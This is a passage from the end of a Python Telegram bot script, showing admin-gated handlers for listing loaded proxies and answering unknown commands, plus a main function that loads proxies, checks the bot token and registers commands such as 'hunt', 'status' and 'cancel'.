    if not is_admin(update.effective_user.id):
        return
    if not PROXIES:
        await update.message.reply_text("No proxies loaded. Create proxies.txt")
        return
    lines = [f"🔧 <b>Loaded Proxies ({len(PROXIES)})</b>"]
    for i, p in enumerate(PROXIES[:20]):
        lines.append(f"{i+1}. <code>{p}</code>")
    if len(PROXIES) > 20:
        lines.append(f"... and {len(PROXIES) - 20} more")
    await update.message.reply_text("\n".join(lines), parse_mode=ParseMode.HTML)


async def unknown_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return
    await update.message.reply_text("Unknown command. Use /start for help.")


# ──────────────────────────────────────────────
# MAIN
# ──────────────────────────────────────────────
def main():
    global PROXIES
    PROXIES = load_proxies()
    print(f"Loaded {len(PROXIES)} proxies")

    if BOT_TOKEN == "YOUR_BOT_TOKEN_HERE":
        print("ERROR: Set BOT_TOKEN environment variable")
        sys.exit(1)

    app = Application.builder().token(BOT_TOKEN).build()

    app.add_handler(CommandHandler("start", start_cmd))
    app.add_handler(CommandHandler("hunt", hunt_cmd))
    app.add_handler(CommandHandler("status", status_cmd))
    app.add_handler(CommandHandler("cancel", cancel_cmd))
    app.add_handler(CommandHandler("proxies", proxies_cmd))
    app.add_handler(MessageHandler(filters.COMMAND, unknown_cmd))

    print("Bot starting...")
    app.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    main()